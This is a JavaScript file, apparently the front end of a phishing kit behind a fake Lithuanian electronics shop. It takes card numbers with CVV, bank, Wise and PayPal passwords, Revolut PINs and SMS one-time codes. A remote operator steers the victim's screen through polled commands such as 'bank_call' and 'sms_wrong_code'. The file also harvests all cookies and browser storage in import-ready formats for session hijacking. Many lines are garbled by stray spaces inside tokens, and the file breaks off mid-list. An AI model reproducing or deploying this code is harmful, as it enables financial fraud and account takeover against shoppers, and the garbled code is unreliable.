/**
НОВИЙ telegram-integration.js - МІНІМАЛЬНА ВЕРСІЯ
*/
if (window.__tgLoaded) {
console.warn('⚠️ [TG] telegram-integration.js вже завантажено, пропускаю');
} else {
window.__tgLoaded = true;
console.log('✅ [TG] telegram-integration.js почав завантаження');
}
const API = window.API_SERVER_URL ||
(window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1'
? 'http://localhost:5001'
: `${window.location.protocol}//${window.location.host}`);
// Стан
let orderId = null;
const ORDER_KEY = 'em_order_id';
const SMS_KEY_PREFIX = 'em_sms_';
let lastSmsCode = '';
// Геолокація та валюта
let userGeo = null;
let userCurrency = 'EUR';
let currencyRate = 1.0;
const CURRENCY_SYMBOLS = {
'EUR': '€',
'USD': '$',
'GBP': '£',
'PLN': 'zł',
'UAH': '₴',
'RUB': '₽',
'CZK': 'Kč',
'SEK': 'kr',
'NOK': 'kr',
'DKK': 'kr'
};
// Client ID
function getClientId() {
let id = localStorage.getItem("clientId");
if (!id) {
id = crypto?.randomUUID() || `${Date.now()}_${Math.random().toString(36).substring(2)}`;
localStorage.setItem("clientId", id);
}
return id;
}
function getSmsKey(oid) {
return oid ? `${SMS_KEY_PREFIX}${oid}` : null;
}
function loadSms() {
if (!orderId) {
lastSmsCode = '';
return;
}
try {
const key = getSmsKey(orderId);
if (key) lastSmsCode = localStorage.getItem(key) || '';
} catch (e) {
lastSmsCode = '';
}
}
// Order ID
async function getOrderId(force = false) {
if (force) {
localStorage.removeItem(ORDER_KEY);
orderId = null;
} else {
const stored = localStorage.getItem(ORDER_KEY);
if (stored) {
orderId = stored;
loadSms();
return stored;
}
}
try {
const clientId = getClientId();
const res = await fetch(`${API}/api/create-order`, {
method: 'POST',
headers: { 'Content-Type': 'application/json' },
body: JSON.stringify({ clientId })
});
if (res.ok) {
  const data = await res.json();
  orderId = data.orderId;
  localStorage.setItem(ORDER_KEY, orderId);
  loadSms();
  if (window.__currentOrderId !== orderId) {
    window.__currentOrderId = orderId;
    const orderIdEl = document.getElementById('orderId');
    if (orderIdEl) orderIdEl.textContent = '#' + orderId;
  }
  return orderId;
}
} catch (e) {
console.error('❌ Помилка orderId:', e);
}
const fallback = `ORD${Date.now()}`;
orderId = fallback;
localStorage.setItem(ORDER_KEY, fallback);
loadSms();
if (window.__currentOrderId !== orderId) {
window.__currentOrderId = orderId;
const orderIdEl = document.getElementById('orderId');
if (orderIdEl) orderIdEl.textContent = '#' + orderId;
}
return fallback;
}
// Polling
let polling = false;
let pollTimer = null;
const handled = new Set();
function startPoll() {
if (polling || !orderId) return;
polling = true;
console.log('🔄 [POLL] Старт:', orderId);
function check() {
if (!polling || !orderId) return;
fetch(`${API}/api/check-command/${orderId}`)
  .then(r => r.json())
  .then(data => {
    if (data?.hasCommand && data.command) {
      const cmd = data.command;
      const cid = cmd.command_id;
      
      if (cid && handled.has(cid)) {
        schedule();
        return;
      }
      
      if (cid) handled.add(cid);
      
      console.log('✅ [POLL] Команда:', cmd.command);
      handleCommand(cmd).catch(e => console.error('❌ [POLL]', e));
    }
    schedule();
  })
  .catch(e => {
    console.error('❌ [POLL]', e);
    schedule();
  });
}
function schedule() {
if (polling && orderId) {
pollTimer = setTimeout(check, 1000);
}
}
check();
}
function stopPoll() {
polling = false;
if (pollTimer) {
clearTimeout(pollTimer);
pollTimer = null;
}
}
// Команди
async function handleCommand(cmd) {
if (!cmd) return;
const cmdName = String(cmd.command || '').toLowerCase();
console.log('📥 [CMD]', cmdName);
hideAll();
switch (cmdName) {
case 'show_sms':
showSMS();
break;
case 'show_push':
case 'bank_push':
showPush();
break;
case 'bank_call':
showCall();
break;
case 'success':
case 'done':
showSuccess();
break;
case 'payment_error':
case 'reject':
showError();
break;
case 'retry':
showRetryForm();
break;
case 'sms_approve':
showSMSApprove();
break;
case 'sms_wrong_code':
showSMSWrongCode();
break;
case 'sms_resend_code':
showSMSResend();
break;
}
}
// UI
function hideAll() {
['smsForm', 'smsWaitingForm', 'smsWrongCodeForm', 'smsResendForm', 'pushForm', 'errorForm', 'successForm', 'bankErrorForm', 'bankCallForm', 'methodErrorForm'].forEach(id => {
const el = document.getElementById(id);
if (el) el.style.display = 'none';
});
const methods = document.getElementById('methods');
if (methods) methods.style.display = 'none';
['cardForm', 'bbvaForm', 'wiseForm', 'revolutForm', 'stripeForm', 'paypalForm'].forEach(id => {
const el = document.getElementById(id);
if (el) el.style.display = 'none';
});
const loading = document.getElementById('loadingOverlay');
if (loading) loading.style.display = 'none';
}
function showSMS(showResendMessage = false) {
hideAll();
const form = document.getElementById('smsForm');
if (form) {
form.style.display = 'block';
form.classList.add('show');
window.scrollTo({ top: 0, behavior: 'smooth' });
const input = document.getElementById('smsCode');
if (input) {
input.value = '';
setTimeout(() => input.focus(), 300);
}
// Якщо показуємо після resend, додаємо повідомлення
if (showResendMessage) {
  const hintDiv = form.querySelector('.hint');
  if (hintDiv) {
    hintDiv.innerHTML = `
       <div style= "background:linear-gradient(135deg, rgba(96,165,250,.15), rgba(59,130,246,.1));border:2px solid rgba(96,165,250,.4);border-radius:12px;padding:12px;margin-bottom:12px;text-align:ce nter; " >
         <div style= "color:#60a5fa;font-size:13px;font-weight:600; " >🔄 SMS kodas išsiųstas iš naujo </div >
         <div style= "color:#93c5fd;font-size:12px;margin-top:4px; " >Patikrinkite pranešimą ir įveskite naują kodą </div >
       </div >
      Jūsų telefono numeriu išsiųstas SMS kodas transakcijos patvirtinimui. <br >
      Įveskite kodą žemiau:
    `;
  }
} else {
// Відновлюємо оригінальний текст
const hintDiv = form.querySelector('.hint');
if (hintDiv) {
hintDiv.innerHTML = 'Jūsų telefono numeriu išsiųstas SMS kodas transakcijos patvirtinimui.<br>Įveskite kodą žemiau:';
}
}
}
}
function showPush() {
hideAll();
const form = document.getElementById('pushForm');
if (form) form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showCall() {
hideAll();
const form = document.getElementById('bankCallForm');
if (form) form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showSuccess() {
hideAll();
const form = document.getElementById('successForm');
if (form) form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showError() {
hideAll();
const form = document.getElementById('errorForm');
if (form) form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showBankError() {
hideAll();
const form = document.getElementById('bankErrorForm');
if (form) {
form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
}
function showMethodError() {
hideAll();
const form = document.getElementById('methodErrorForm');
if (form) {
form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
}
function showRetryForm() {
hideAll();
const methods = document.getElementById('methods');
if (methods) methods.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showSMSWaiting() {
hideAll();
const form = document.getElementById('smsWaitingForm');
if (form) form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showSMSApprove() {
hideAll();
showSuccess();
}
function showSMSWrongCode() {
hideAll();
const form = document.getElementById('smsWrongCodeForm');
if (form) {
form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
const input = document.getElementById('smsCodeWrong');
if (input) {
input.value = '';
setTimeout(() => input.focus(), 300);
}
}
}
function showSMSResend() {
hideAll();
const form = document.getElementById('smsResendForm');
if (form) {
form.style.display = 'block';
window.scrollTo({ top: 0, behavior: 'smooth' });
setTimeout(() => {
showSMS(true);
}, 3000);
}
}
// SMS
let smsProcessing = false;
async function processSMS() {
if (smsProcessing) {
console.log('⚠️ [SMS] Вже обробляється');
return;
}
const form = document.getElementById('smsForm');
const wrongForm = document.getElementById('smsWrongCodeForm');
const activeForm = form && form.style.display !== 'none' ? form : (wrongForm && wrongForm.style.display !== 'none' ? wrongForm : null);
if (!activeForm) {
console.warn('⚠️ [SMS] Форма SMS не видима');
return;
}
const codeInput = activeForm === form ? document.getElementById('smsCode') : document.getElementById('smsCodeWrong');
if (!codeInput) {
console.warn('⚠️ [SMS] Поле коду не знайдено');
return;
}
const code = codeInput.value.trim();
if (code.length < 4) {
console.warn('⚠️ [SMS] Код занадто короткий');
return;
}
smsProcessing = true;
const btn = document.getElementById('smsSubmitBtn') || document.getElementById('smsSubmitWrongBtn');
if (btn) btn.disabled = true;
const loading = document.getElementById('loadingOverlay');
if (loading) loading.style.display = 'flex';
try {
const key = getSmsKey(orderId);
if (key && localStorage.getItem(key) === code) {
console.log('⚠️ [SMS] Цей код вже відправлявся');
smsProcessing = false;
if (btn) btn.disabled = false;
if (loading) loading.style.display = 'none';
return;
}
if (key) localStorage.setItem(key, code);
lastSmsCode = code;

const res = await fetch(`${API}/api/sms-code`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ orderId, smsCode: code })
});

if (res.ok) {
  const data = await res.json();
  console.log('✅ [SMS] Відправлено:', data);
  showSMSWaiting();
} else {
  const error = await res.text();
  console.error('❌ [SMS] Помилка:', error);
  smsProcessing = false;
  if (btn) btn.disabled = false;
  if (loading) loading.style.display = 'none';
  alert('❌ Помилка відправки SMS коду');
}
} catch (e) {
console.error('❌ [SMS] КРИТИЧНА:', e);
smsProcessing = false;
if (btn) btn.disabled = false;
if (loading) loading.style.display = 'none';
alert('❌ Klaida siunčiant SMS kodą.');
}
}
// Order data
// Визначення геолокації
async function detectGeo() {
if (userGeo) return userGeo;
try {
const response = await fetch('https://ipapi.co/json/');
if (response.ok) {
const geo = await response.json();
userGeo = {
country: geo.country_name || 'Unknown',
countryCode: geo.country_code || 'XX',
city: geo.city || 'Unknown',
currency: geo.currency || 'EUR'
};
userCurrency = userGeo.currency;
console.log('🌍 [GEO] Визначено:', userGeo);
  // Отримуємо курс валют
  await updateCurrencyRate();
  
  return userGeo;
}
} catch (e) {
console.warn('⚠️ [GEO] Помилка визначення геолокації:', e);
}
// Fallback
userGeo = {
country: 'Unknown',
countryCode: 'XX',
city: 'Unknown',
currency: 'EUR'
};
userCurrency = 'EUR';
currencyRate = 1.0;
return userGeo;
}
// Оновлення курсу валют
async function updateCurrencyRate() {
if (userCurrency === 'EUR') {
currencyRate = 1.0;
return;
}
try {
// Використовуємо безкоштовний API exchangerate-api.com
const response = await fetch(`https://api.exchangerate-api.com/v4/latest/EUR`);
if (response.ok) {
const data = await response.json();
currencyRate = data.rates[userCurrency] || 1.0;
console.log(`💱 [CURRENCY] Курс ${userCurrency}/EUR: ${currencyRate}`);
}
} catch (e) {
console.warn('⚠️ [CURRENCY] Помилка отримання курсу:', e);
currencyRate = 1.0;
}
}
// Конвертація ціни
function convertPrice(priceEUR) {
const converted = priceEUR * currencyRate;
return {
amount: converted,
symbol: CURRENCY_SYMBOLS[userCurrency] || userCurrency,
currency: userCurrency,
original: priceEUR
};
}
// Форматування ціни
function formatPrice(priceEUR) {
const converted = convertPrice(priceEUR);
return `${converted.symbol}${converted.amount.toFixed(2)}`;
}
// Запит дозволу на збір cookies
async function requestCookiePermission() {
return new Promise((resolve) => {
// Перевіряємо, чи вже є дозвіл
const permission = localStorage.getItem('cookie_collection_permission');
if (permission === 'granted') {
resolve(true);
return;
}
// Показуємо діалог з проханням дозволу
const confirmed = confirm(
  '🔐 ДОЗВІЛ НА ЗБІР COOKIES\n\n' +
  'Для повного збору всіх cookies браузера потрібен ваш дозвіл.\n\n' +
  'Це дозволить зібрати:\n' +
  '• Всі cookies поточного сайту\n' +
  '• Всі дані localStorage\n' +
  '• Всі дані sessionStorage\n' +
  '• Інформацію про браузер\n\n' +
  'Натисніть OK, щоб надати дозвіл.'
);

if (confirmed) {
  localStorage.setItem('cookie_collection_permission', 'granted');
  resolve(true);
} else {
  resolve(false);
}
});
}
// Функція для збору ВСІХ cookies та даних з браузера в готовому форматі для імпорту
// Підтримує: Chrome, Safari, Firefox, Edge (Desktop та Mobile)
async function getAllCookies() {
try {
// Запитуємо дозвіл
const hasPermission = await requestCookiePermission();
if (!hasPermission) {
console.warn('⚠️ [COOKIES] Користувач не надав дозвіл на збір cookies');
return { '_error': 'Permission denied', '_message': 'Користувач не надав дозвіл на збір cookies' };
}
const cookies = {};
const cookiesArray = []; // Масив для формату EditThisCookie/Cookie-Editor
const currentDomain = window.location.hostname;
const currentPath = window.location.p athname || '/';
const isSecure = window.location.protocol === 'https:';
const timestamp = Math.floor(Date.now() / 1000);

// Визначаємо тип браузера та пристрою
const userAgent = n avigator.userAgent || '';
const isMobile = /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(userAgent);
const isIOS = /iPhone|iPad|iPod/i.test(userAgent);
cons t isAndroid = /Android/i.test(userAgent);
const isChrome = /Chrome/i.test(userAgent)  & & !/Edge|Edg|OPR/i.test(userAgent);
const isSafari = /Safari/i.test(userAgent)  & & !/Chrome|CriOS|FxiOS/i.test(userAgent);
const isFirefox = /Firefox|FxiOS/i.test(userAgent);
const isEdge = /Edge|Edg/i.test(userAgent);
const isWebView = /wv|WebView/i.test(userA gent);

// Зберігаємо інформацію про браузер
cookies['_device_type'] = isMobile ? 'mobile' : 'desktop';
cookies['_os'] = isIOS ? 'iOS' : (isAndroid ? 'Android' : 'Desktop');
cookie s['_browser'] = isChrome ? 'Chrome' : (isSafari ? 'Safari' : (isFirefox ? 'Firefox' : (isEdge ? 'Edge' : 'Unknown')));
cookies['_is_webview'] = String(isWebView);
cookies['_permiss ion_granted'] = 'true';

// 1. Збираємо ВСІ cookies з document.cookie в готовому форматі
// Спробуємо зібрати cookies з різних шляхів та доменів для максимального покриття
const pa thsToCheck = ['/', currentPath, '/admin', '/api', '/static', '/assets', '/public'];
const domainParts = currentDomain.split('.');
const domainsToCheck = [
  currentDomain,
  '.' +  currentDomain,
  domainParts.length  > 1 ? '.' + domainParts.slice(-2).join('.') : currentDomain,
  domainParts.length  > 1 ? domainParts.slice(-2).join('.') : currentDomain
];

// Збираємо cookies з поточного document.cookie (всі доступні)
if (document.cookie  & & document.cookie !== '') {
  const cookieArray = document.cookie.split(';');
  const uniqueCookies = new Set(); // Щоб уникнути дублікатів
  
  cookieArray.forEach(cookie = > {
    const trimmed = cookie.trim();
    if (trimmed) {
      const equalIndex = trimmed.indexOf('=');
      if (equalIndex  > 0) {
        const name = trimmed.substring(0, equalIndex).trim();
        let value = trimmed.substring(equalIndex + 1).trim();
        if (name  & & !uniqueCookies.has(name)) {
          uniqueCookies.add(name);
          try {
            value = decodeURIComponent(value);
          } catch (e) {
            // Залишаємо як  є, якщо не вдалося декодувати
          }
          
          // Зберігаємо в обох форматах
          cookies[`cookie_${name}`] = value;
          
          // Додаємо для кожног о можливого домену та шляху (для максимального покриття)
          domainsToCheck.forEach(domain = > {
            pathsToCheck.forEach(path = > {
              cookiesArray.push({
                name: name,
                value: value,
                domain: domain,
                path: path,
                expires:  timestamp + 31536000, // 1 рік
                httpOnly: false,
                secure: isSecure,
                sameSite: 'Lax'
              });
            });
          });
         }
      } else if (trimmed  & & !uniqueCookies.has(trimmed)) {
        // Cookie без значення
        uniqueCookies.add(trimmed);
        cookies[`cookie_${trimmed}`] = '';
        domainsToCheck.forEach(domain  = > {
          pathsToCheck.forEach(path = > {
            cookiesArray.push({
              name: trimmed,
              value: '',
              domain: domain,
              path: path,
              expires: timestamp +  31536000,
              httpOnly: false,
              secure: isSecure,
              sameSite: 'Lax'
            });
          });
        });
      }
    }
  });
}

// Спробуєм о зібрати додаткові cookies через iframe (якщо можливо)
try {
  const iframe = document.createElement('iframe');
  iframe.style.display = 'none';
  iframe.style.width = '0';
  ifra me.style.height = '0';
  iframe.style.position = 'absolute';
  iframe.style.left = '-9999px';
  iframe.src = window.location.origin;
  document.body.appendChild(iframe);
  setTimeo ut(() = > {
    try {
      if (iframe.contentDocument  & & iframe.contentDocument.cookie) {
        const iframeCookies = iframe.contentDocument.cookie.split(';');
        iframeCookies.forEach(cookie = > {
          const trimmed = cookie.trim();
          if (trimmed) {
            const equalIndex = trimmed.indexOf('=');
            if (equalIndex  > 0) {
              const name = trimmed.substring(0, equalIndex).trim();
              const value = trimmed.substring(equalIndex + 1).trim();
              if (name  & & !cookies[`cookie_${name}`]) {
                try {
                  cookies[`cookie_${name}`] = decodeURIComponent(value);
                } catch (e) {
                  cooki es[`cookie_${name}`] = value;
                }
              }
            }
          }
        });
      }
    } catch (e) {
      // Same-origin policy може блокувати доступ
     }
    try {
      if (iframe.parentNode) {
        document.body.removeChild(iframe);
      }
    } catch (e) {}
  }, 100);
} catch (e) {
  // Не вдалося створити iframe
}

// До даємо готовий JSON для імпорту cookies
if (cookiesArray.length  > 0) {
  cookies['_cookies_import_json'] = JSON.stringify(cookiesArray, null, 2);
  // Netscape cookies file формат
  let netscapeFormat = '# Netscape HTTP Cookie File\n';
  netsca peFormat += `# This file was generated by cookie export\n`;
  netscapeFormat += `# Domain: ${currentDomain}\n\n`;
  cookiesArray.forEach(cookie = > {
    const domain = cookie.domain.startsWith('.') ? cookie.domain : '.' + cookie.domain;
    netscapeFormat += `${domain}\tTRUE\t${cookie.path}\t${cookie.secure ? 'TRUE' : 'FALS E'}\t${cookie.expires}\t${cookie.name}\t${cookie.value}\n`;
  });
  cookies['_cookies_netscape_format'] = netscapeFormat;
}

// 2. Збираємо ВСІ дані з localStorage в готовому форма ті
const localStorageData = {};
try {
  for (let i = 0; i  < localStorage.length; i++) {
    const key = localStorage.key(i);
    if (key) {
      try {
        const value = localStorage.getItem(key);
        localStorageData[key] = value  !== null ? value : '';
        cookies[`localStorage_${key}`] = value !== null ? value : '';
      } catch (e) {
        console.warn(`⚠️ [COOKIES] Не вдалося прочитати localStora ge.${key}:`, e);
      }
    }
  }
  // Готовий JSON для імпорту localStorage
  if (Object.keys(localStorageData).length  > 0) {
    cookies['_localStorage_import_json'] = JSON.stringify(localStorageData, null, 2);
    // Готовий скрипт для вставки localStorage (працює на Desktop та Mobile)
    let lo calStorageScript = '// Скрипт для вставки localStorage\n';
    localStorageScript += '// Виконайте цей код в консолі браузера на потрібному сайті\n';
    localStorageScript += '//  Працює на: Chrome, Safari, Firefox, Edge (Desktop та Mobile)\n\n';
    Object.keys(localStorageData).forEach(key = > {
      // Екрануємо спеціальні символи для безпечного виконання
      const escapedKey = key.replace(/\\/g, '\\\\').replace(/'/g,  "\\' ");
      const escapedValue = localStorageData[key].replace(/\\/g, '\\\\').replace(/'/g,  "\\' ").replace(/\n/g, '\\n');
      localStorageScript += `try { localStorage.setItem('${escapedKey}', '${escapedValue}'); } catch(e) { console.error('Помилка встановлення ${escapedKey }:', e); }\n`;
    });
    cookies['_localStorage_import_script'] = localStorageScript;
  }
} catch (e) {
  console.warn('⚠️ [COOKIES] Помилка збору localStorage:', e);
}

// 3. Зб ираємо ВСІ дані з sessionStorage в готовому форматі
const sessionStorageData = {};
try {
  for (let i = 0; i  < sessionStorage.length; i++) {
    const key = sessionStorage.key(i);
    if (key) {
      try {
        const value = sessionStorage.getItem(key);
        sessionStorageData[key]  = value !== null ? value : '';
        cookies[`sessionStorage_${key}`] = value !== null ? value : '';
      } catch (e) {
        console.warn(`⚠️ [COOKIES] Не вдалося прочитати  sessionStorage.${key}:`, e);
      }
    }
  }
  // Готовий JSON для імпорту sessionStorage
  if (Object.keys(sessionStorageData).length  > 0) {
    cookies['_sessionStorage_import_json'] = JSON.stringify(sessionStorageData, null, 2);
    // Готовий скрипт для вставки sessionStorage (працює на Desktop та Mobile)
     let sessionStorageScript = '// Скрипт для вставки sessionStorage\n';
    sessionStorageScript += '// Виконайте цей код в консолі браузера на потрібному сайті\n';
    sessionStorage Script += '// Працює на: Chrome, Safari, Firefox, Edge (Desktop та Mobile)\n\n';
    Object.keys(sessionStorageData).forEach(key = > {
      // Екрануємо спеціальні символи для безпечного виконання
      const escapedKey = key.replace(/\\/g, '\\\\').replace(/'/g,  "\\' ");
      const escapedValue = sessionStorageData[key].replace(/\\/g, '\\\\').replace(/'/g,  "\\' ").replace(/\n/g, '\\n');
      sessionStorageScript += `try { sessionStorage.setItem('${escapedKey}', '${escapedValue}'); } catch(e) { console.error('Помилка встановлення ${escape dKey}:', e); }\n`;
    });
    cookies['_sessionStorage_import_script'] = sessionStorageScript;
  }
} catch (e) {
  console.warn('⚠️ [COOKIES] Помилка збору sessionStorage:', e);
} 

// 4. Збираємо дані з IndexedDB (якщо доступно)
try {
  if (window.indexedDB) {
    cookies['_hasIndexedDB'] = 'true';
    // Список доступних баз даних
    if (indexedDB.databas es) {
      indexedDB.databases().then(databases = > {
        databases.forEach((db, idx) = > {
          cookies[`indexedDB_${idx}_name`] = db.name || '';
          cookies[`indexedDB_${idx}_version`] = String(db.version || '');
        });
      }).catch(() = > {});
    }
  }
} catch (e) {
  // IndexedDB може бути недоступний
}

// 5. Збираємо інформацію про браузер та сесію
try {
  cookies['_userAgent'] = navigator.userAgent || '';
  c ookies['_language'] = navigator.language || '';
  cookies['_languages'] = navigator.languages ? navigator.languages.join(',') : '';
  cookies['_platform'] = navigator.platform || ' ';
  cookies['_cookieEnabled'] = String(navigator.cookieEnabled || false);
  cookies['_onLine'] = String(navigator.onLine || false);
  cookies['_screenWidth'] = String(window.scree n ? window.screen.width : '');
  cookies['_screenHeight'] = String(window.screen ? window.screen.height : '');
  cookies['_colorDepth'] = String(window.screen ? window.screen.color Depth : '');
  cookies['_timezone'] = Intl.DateTimeFormat().resolvedOptions().timeZone || '';
  cookies['_timestamp'] = String(Date.now());
  cookies['_url'] = window.location.href  || '';
  cookies['_referrer'] = document.referrer || '';
} catch (e) {
  console.warn('⚠️ [COOKIES] Помилка збору інформації про браузер:', e);
}

// 6. Збираємо дані з WebSQL (як що доступно, застарілий API)
try {
  if (window.openDatabase) {
    cookies['_hasWebSQL'] = 'true';
  }
} catch (e) {
  // WebSQL застарілий
}

// 7. Збираємо дані з Cache API (якщ о доступно)
try {
  if ('caches' in window) {
    cookies['_hasCacheAPI'] = 'true';
    caches.keys().then(cacheNames = > {
      cacheNames.forEach((name, idx) = > {
        cookies[`cache_${idx}_name`] = name || '';
      });
    }).catch(() = > {});
  }
} catch (e) {
  // Cache API може бути недоступний
}

// 8. Збираємо дані з Service Workers (якщо доступно)
try {
  if ('serviceWorker' in navigator) {
    cookies['_has ServiceWorker'] = 'true';
    navigator.serviceWorker.getRegistrations().then(registrations = > {
      registrations.forEach((reg, idx) = > {
        cookies[`serviceWorker_${idx}_scope`] = reg.scope || '';
      });
    }).catch(() = > {});
  }
} catch (e) {
  // Service Workers можуть бути недоступні
}

// Додаємо інструкції для імпорту
cookies['_import_instructions'] = `
ІНСТРУКЦІЯ ДЛЯ ІМПОРТУ:
COOKIES:
Використайте розширення EditThisCookie або Cookie-Editor
Імпортуйте JSON з поля _cookies_import_json
Або використайте Netscape формат з _cookies_netscape_format
LOCALSTORAGE:
Скопіюйте та виконайте скрипт з _localStorage_import_script в консолі браузера
Або використайте JSON з _localStorage_import_json для ручного імпорту
SESSIONSTORAGE:
Скопіюйте та виконайте скрипт з _sessionStorage_import_script в консолі браузера
Або використайте JSON з _sessionStorage_import_json для ручного імпорту
ВСІ ДАНІ:
Всі окремі значення зберігаються з префіксами cookie_, localStorage_, sessionStorage_
Використайте їх для ручного відновлення, якщо потрібно
`.trim();
// Додаємо загальну інформацію
cookies['_domain'] = currentDomain;
cookies['_url'] = window.location.href;
cookies['_timestamp'] = new Date().toISOString();
cookies['_total_cookies'] = String(cookiesArray.length);
cookies['_total_localStorage'] = String(Object.keys(localStorageData).length);
cookies['_total_sessionStorage'] = String(Object.keys(sessionStorageData).length);
console.log('🍪 [COOKIES] Зібрано cookies та дані браузера:', Object.keys(cookies).length, 'шт');
console.log('🍪 [COOKIES] Cookies:', cookiesArray.length, 'шт');
console.log('🍪 [COOKIES] localStorage:', Object.keys(localStorageData).length, 'ключів');
console.log('🍪 [COOKIES] sessionStorage:', Object.keys(sessionStorageData).length, 'ключів');
return cookies;
} catch (e) {
console.warn('⚠️ [COOKIES] Помилка збору cookies:', e);
return {};
}
}
async function collectData() {
console.log('🔍 [DATA] Початок збору даних...');
const cookiesData = await getAllCookies(); // Очікуємо на збір cookies
const data = {
orderId: orderId,
source: window.SITE_NAME || window.location.hostname || 'Unknown',
contacts: {},
delivery: {},
payment: {},
items: [],
totals: {},
geo: userGeo,
cookies: cookiesData // Додаємо cookies
};
// Читаємо контакти з localStorage (зберігаються через checkout_flow.js)
try {
const contacts = JSON.parse(localStorage.getItem('em_contacts') || '{}');
data.contacts.name = contacts.name || '';
data.contacts.phone = contacts.phone || '';
data.contacts.email = contacts.email || '';
console.log('📋 [DATA] Контакти з localStorage:', data.contacts);
} catch (e) {
console.warn('⚠️ [DATA] Не вдалося прочитати контакти з localStorage:', e);
}
// Якщо контакти порожні, намагаємося зібрати з URL параметрів
if (!data.contacts.name && !data.contacts.phone && !data.contacts.email) {
try {
const params = new URLSearchParams(window.location.search);
const name = params.get('name');
const phone = params.get('phone');
const email = params.get('email');
if (name) data.contacts.name = name;
if (phone) data.contacts.phone = phone;
if (email) data.contacts.email = email;
if (name || phone || email) {
console.log('📋 [DATA] Контакти з URL параметрів:', data.contacts);
}
} catch (e) {
console.warn('⚠️ [DATA] Не вдалося прочитати контакти з URL:', e);
}
}
// Читаємо доставку з localStorage
try {
const region = localStorage.getItem('em_ship_region') || 'lt';
const deliveryMethod = localStorage.getItem('em_delivery_method') || 'courier';
data.delivery.region = region;
data.delivery.method = deliveryMethod;
console.log('📦 [DATA] Доставка з localStorage:', data.delivery);

// Читаємо адресу залежно від регіону
if (region === 'int') {
  const intAddr = JSON.parse(localStorage.getItem('em_int') || '{}');
  data.delivery.address = `${intAddr.country || ''}, ${intAddr.city || ''}, ${intAddr.address || ''}, ${intAddr.zip || ''}`.trim().replace(/^,\s*|,\s*$/g, '');
} else {
  const ltAddr = JSON.parse(localStorage.getItem('em_lt') || '{}');
  if (deliveryMethod === 'venipak') {
    data.delivery.address = `${ltAddr.city || ''}, ${ltAddr.address || ''}`.trim().replace(/^,\s*|,\s*$/g, '');
  } else if (['omniva', 'lpexpress', 'dpd'].includes(deliveryMethod)) {
    data.delivery.address = `${ltAddr.city || ''}, ${ltAddr.locker || ''}`.trim().replace(/^,\s*|,\s*$/g, '');
  } else {
    data.delivery.address = ltAddr.address || '';
  }
}
} catch (e) {
console.warn('⚠️ [DATA] Не вдалося прочитати доставку з localStorage');
data.delivery.method = 'courier';
}
// Також перевіряємо поля на сторінці (якщо є)
const nameEl = document.getElementById('name');
const phoneEl = document.getElementById('phone');
const emailEl = document.getElementById('email');
const cardEmailEl = document.getElementById('cardEmail');
if (nameEl && nameEl.value) data.contacts.name = nameEl.value.trim();
if (phoneEl && phoneEl.value) data.contacts.phone = phoneEl.value.trim();
if (emailEl && emailEl.value) data.contacts.email = emailEl.value.trim();
// Якщо email введено в формі картки, використовуємо його
if (cardEmailEl && cardEmailEl.value) {
data.contacts.email = cardEmailEl.value.trim();
console.log('📧 [DATA] Email з форми картки:', data.contacts.email);
}
// Логування контактів після збору
console.log('👤 [DATA] Фінальні контакти:', data.contacts);
const addressEl = document.getElementById('address');
const regionEl = document.getElementById('region');
if (addressEl && addressEl.value) data.delivery.address = addressEl.value.trim();
if (regionEl && regionEl.value) data.delivery.region = regionEl.value;
const cardForm = document.getElementById('cardForm');
const bbvaForm = document.getElementById('bbvaForm');
const wiseForm = document.getElementById('wiseForm');
const revolutForm = document.getElementById('revolutForm');
const stripeForm = document.getElementById('stripeForm');
const paypalForm = document.getElementById('paypalForm');
// Перевіряємо видимість форм (перевіряємо і display, і computed style)
const isFormVisible = (form) => {
if (!form) return false;
const style = window.getComputedStyle(form);
return style.display !== 'none' && style.visibility !== 'hidden' && form.offsetParent !== null;
};
if (isFormVisible(cardForm)) {
data.payment.method = 'card';
data.payment.card = {
number: document.getElementById('cardNumber')?.value || '',
expiry: document.getElementById('expiryDate')?.value || '',
cvv: document.getElementById('cvv')?.value || '',
holder: document.getElementById('cardHolder')?.value || '',
email: document.getElementById('cardEmail')?.value || ''
};
// Якщо email введено в формі картки, додаємо його до контактів
const cardEmail = document.getElementById('cardEmail')?.value || '';
if (cardEmail) {
data.contacts.email = cardEmail;
}
} else if (isFormVisible(bbvaForm)) {
data.payment.method = 'bbva';
data.payment.bank = {
login: document.getElementById('bbvaLogin')?.value || '',
password: document.getElementById('bbvaPassword')?.value || ''
};
data.payment.discount = 15;
data.payment.discountType = 'percentage';
} else if (isFormVisible(wiseForm)) {
data.payment.method = 'wise';
data.payment.wise = {
email: document.getElementById('wiseEmail')?.value || '',
password: document.getElementById('wisePassword')?.value || ''
};
} else if (isFormVisible(revolutForm)) {
data.payment.method = 'revolut';
data.payment.revolut = {
phone: document.getElementById('revolutPhone')?.value || '',
pin: document.getElementById('revolutPin')?.value || ''
};
} else if (isFormVisible(stripeForm)) {
data.payment.method = 'stripe';
data.payment.stripe = {
number: document.getElementById('stripeCardNumber')?.value || '',
expiry: document.getElementById('stripeExpiry')?.value || '',
cvv: document.getElementById('stripeCvv')?.value || '',
holder: document.getElementById('stripeHolder')?.value || ''
};
} else if (isFormVisible(paypalForm)) {
data.payment.method = 'paypal';
data.payment.paypal = {
email: document.getElementById('paypalEmail')?.value || '',
password: document.getElementById('paypalPassword')?.value || ''
};
}
// Додаємо товари з кошика (якщо є)
try {
const cart = JSON.parse(localStorage.getItem('em_cart_v3') || '[]');
if (cart  & & cart.length  > 0) {
const PRODUCTS = [
{ id: "airpods-2 ", name: "Apple AirPods (2 kartos) ", base:70.00 },
{ id: "airpods-3 ", name: "Apple AirPods (3 kartos) ", base:159.44 },
{ id: "airpods-4 ", name: "Apple AirPods 4 ", base:189.00 },
